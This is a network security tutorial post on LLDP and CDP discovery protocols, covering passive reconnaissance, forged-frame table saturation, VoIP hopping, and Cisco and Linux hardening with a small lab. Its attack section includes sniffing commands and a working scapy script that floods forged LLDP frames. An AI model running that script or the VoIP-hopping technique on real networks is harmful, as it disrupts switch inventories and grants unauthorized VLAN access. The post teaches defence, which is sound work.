---
title: "LLDP and CDP: the discovery protocols that tell your network to whoever listens"
description: "CDP and LLDP announce model, software version, VLAN and management IP on every port. How they are exploited for reconnaissance and VoIP hopping, and how to restrict them on Cisco switches and Linux hosts."
slug: "lldp-cdp-discovery-protocol-security"
date: 2026-12-14T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Linux
    - Packet Analysis
keywords:
    - LLDP
    - CDP
    - discovery
    - reconnaissance
    - VoIP hopping
    - CDPwn
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "lldpd — LLDP/CDP implementation for Linux"
    description: "Documentation for lldpd and the lldpcli client used in the examples."
    website: https://lldpd.github.io/
  - title: "CVE-2020-3110 — CDP parser vulnerability (CDPwn)"
    description: "NVD entry for one of the memory corruption vulnerabilities in CDP packet parsing."
    website: https://nvd.nist.gov/vuln/detail/CVE-2020-3110
  - title: "Scapy — documentation"
    description: "Library used to build LLDP frames (scapy.contrib.lldp module)."
    website: https://scapy.readthedocs.io/en/latest/
---

## Why it matters

Every modern switch, IP phone and access point speaks a layer 2 *neighbor discovery* protocol: **LLDP** (IEEE 802.1AB, standard) or **CDP** (Cisco, proprietary). They are used to build the topology and configure VoIP phones, but the frames are sent **in cleartext, without authentication, on every port**, including the access ports where any user plugs in. Whoever captures them learns the device model, operating system version, hostname, management address and VLAN: free reconnaissance, even before [a port scan]({{< relref "post/port-scanning-nmap-detection" >}}). Whoever *forges* them can confuse inventories or, in the VoIP case, get into a VLAN they should not have access to. And the parser itself is attack surface: with **CDPwn** (2020) memory corruption vulnerabilities were found in CDP parsing, such as [CVE-2020-3110](https://nvd.nist.gov/vuln/detail/CVE-2020-3110).

## How it works

LLDP uses Ethertype `0x88CC` and the multicast `01:80:C2:00:00:0E`, an address that conforming bridges **do not forward**: the frame reaches only the direct neighbour. CDP uses `01:00:0C:CC:CC:CC` with SNAP. Every frame is a sequence of TLVs (Type-Length-Value); the first three (Chassis ID, Port ID, TTL) are mandatory.

```mermaid
sequenceDiagram
    participant S as Switch (port Gi0/5)
    participant H as Connected host
    loop every 30 s
        S->>H: LLDPDU: ChassisID, PortID, TTL=120,<br/>SysName, SysDescr, MgmtIP, VLAN
    end
    H->>S: LLDPDU (optional): SysName, capabilities
    Note over S,H: no authentication, no encryption,<br/>the neighbour stays in the table until the TTL expires
```

The TTL the neighbour announces is the product of the transmission interval and the *hold multiplier*:

$$\text{TTL} = t_{tx} \cdot m = 30\ \text{s} \cdot 4 = 120\ \text{s}$$

A device that receives a frame with TTL $=0$ immediately removes the neighbour from the table: it is the *shutdown* mechanism and also a disruption tool if the frame is forged. The switch keeps a neighbour table of finite size $N$: if an attacker sends frames with $r$ distinct Chassis IDs per second, the table fills in about $T = N / r$ seconds (with $N = 1000$ and $r = 100$ per second, 10 s), and legitimate neighbours no longer find room or get evicted, depending on the implementation.

## The attack

**Passive reconnaissance.** Just put the network card in listening mode and wait one interval (by default 30 s for LLDP, 60 s for CDP):

```bash
sudo tcpdump -nn -v -i eth0 'ether proto 0x88cc or ether dst 01:00:0c:cc:cc:cc'
# or, with lldpd installed:
sudo lldpcli show neighbors details
```

The output contains `SysDescr` (e.g. IOS version), `MgmtIP` and the physical port: everything needed to look up the known CVEs for that release.

**Forged frame with scapy** to simulate a neighbour (poisoned inventory, table saturation):

```python
from scapy.all import Ether, sendp
from scapy.contrib.lldp import (LLDPDUChassisID, LLDPDUPortID, LLDPDUTimeToLive,
                                 LLDPDUSystemName, LLDPDUEndOfLLDPDU)
import random

def frame(i):
    mac = "02:00:00:%02x:%02x:%02x" % (i >> 16 & 255, i >> 8 & 255, i & 255)
    return (Ether(dst="01:80:c2:00:00:0e", src=mac, type=0x88cc) /
            LLDPDUChassisID(subtype=4, id=mac) /
            LLDPDUPortID(subtype=5, id="Gi0/1") /
            LLDPDUTimeToLive(ttl=120) /
            LLDPDUSystemName(system_name="core-sw-%d" % i) /
            LLDPDUEndOfLLDPDU())

sendp([frame(i) for i in range(1000)], iface="eth0", inter=0.01)
```

**VoIP hopping.** Switches with *LLDP-MED* or CDP assign the voice VLAN to whatever device presents itself as a phone. A host that imitates a phone (tools such as `voiphopper`, or an LLDP daemon configured with MED capabilities) gets the voice VLAN and therefore a second reachable segment, often less filtered. It is the "by introduction" equivalent of [VLAN hopping]({{< relref "post/vlan-hopping-and-switch-hardening" >}}).

## The defence

The principle is the same as in [kernel hardening]({{< relref "post/kernel-hardening-sysctl" >}}): turn off what you don't need, where you don't need it. On access ports towards users there is no reason to send LLDP/CDP; on ports towards phones there is, but limited.

**Cisco IOS switches:** CDP off entirely; LLDP on, but mute on user ports.

```text {hl_lines=[1,6,7]}
no cdp run
lldp run
!
interface range GigabitEthernet1/0/1 - 40
 description ACCESS-UTENTI
 no lldp transmit
 no lldp receive
!
interface GigabitEthernet1/0/48
 description UPLINK-TO-CORE
 lldp transmit
 lldp receive
```

(With `no lldp run` LLDP is turned off everywhere, uplinks included: per-port commands are not enough to turn it back on. If there are phones, leave `lldp transmit` and `lldp receive` on the voice ports too; verify with `show lldp neighbors` and `show cdp neighbors`.)

**Linux hosts:** don't announce more than necessary and don't trust received frames.

```bash {hl_lines=[2,3]}
# /etc/lldpd.d/hardening.conf
configure system description "host"
configure lldp status rx-only
```

`rx-only` makes the host listen but not announce. If the host doesn't need LLDP, `systemctl disable --now lldpd`. As for CDP, `lldpd` handles it with `-c`: avoid it on machines that are not network devices.

**Detection.** An LLDP frame on a user port where there should be no device is a signal: you can count it with Zeek or with a simple filter on the mirror (see [TAP and SPAN]({{< relref "post/network-tap-span-mirroring" >}})) and send it to the [SIEM]({{< relref "post/siem-log-correlation" >}}). Finally, keep the firmware patched: CDPwn hit the parser, not the configuration.

## Lab

With two namespaces connected by a `veth` pair (or two containerlab nodes), install `lldpd` on both.

1. Show what information switch/host A reveals to B with `lldpcli show neighbors details`.
2. On A set `lldpcli configure lldp status rx-only` and check what B sees.
3. Explain why a normal Linux bridge does not propagate LLDP frames between two ports and how that would be changed.

{{< rawhtml >}}
<details><summary>Solution</summary>
<p>1. B sees chassis ID, port ID, <code>SysName</code>, <code>SysDescr</code> (with kernel version) and the management addresses: all in cleartext, without credentials.</p>
<p>2. With <code>rx-only</code> A stops sending LLDPDUs: after <code>TTL</code> seconds (120 by default) B removes A from the neighbour table; with <code>lldpcli show neighbors</code> the entry disappears.</p>
<p>3. <code>01:80:C2:00:00:0E</code> belongs to the reserved range <code>01:80:C2:00:00:0X</code>, which 802.1D bridges do not forward. On Linux you can change this with the bridge's <code>group_fwd_mask</code> bitmask (e.g. <code>echo 0x4000 &gt; /sys/class/net/br0/bridge/group_fwd_mask</code>), but it is not recommended: propagating LLDP hides the real topology and widens who can see whom.</p>
</details>
{{< /rawhtml >}}

## Conclusion

LLDP and CDP are not vulnerabilities: they are features designed for a trusted network. The risk arises when they stay on where the trusted network ends. Rule of thumb: **off on user ports, restricted on phones, on only on uplinks**, and always up to date. It pairs well with [DHCP snooping and DAI]({{< relref "post/dhcp-snooping-dynamic-arp-inspection" >}}) and [STP Guard]({{< relref "post/stp-attacks-bpdu-guard" >}}) to lock down the layer 2 edge.

**Next in the series:** [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
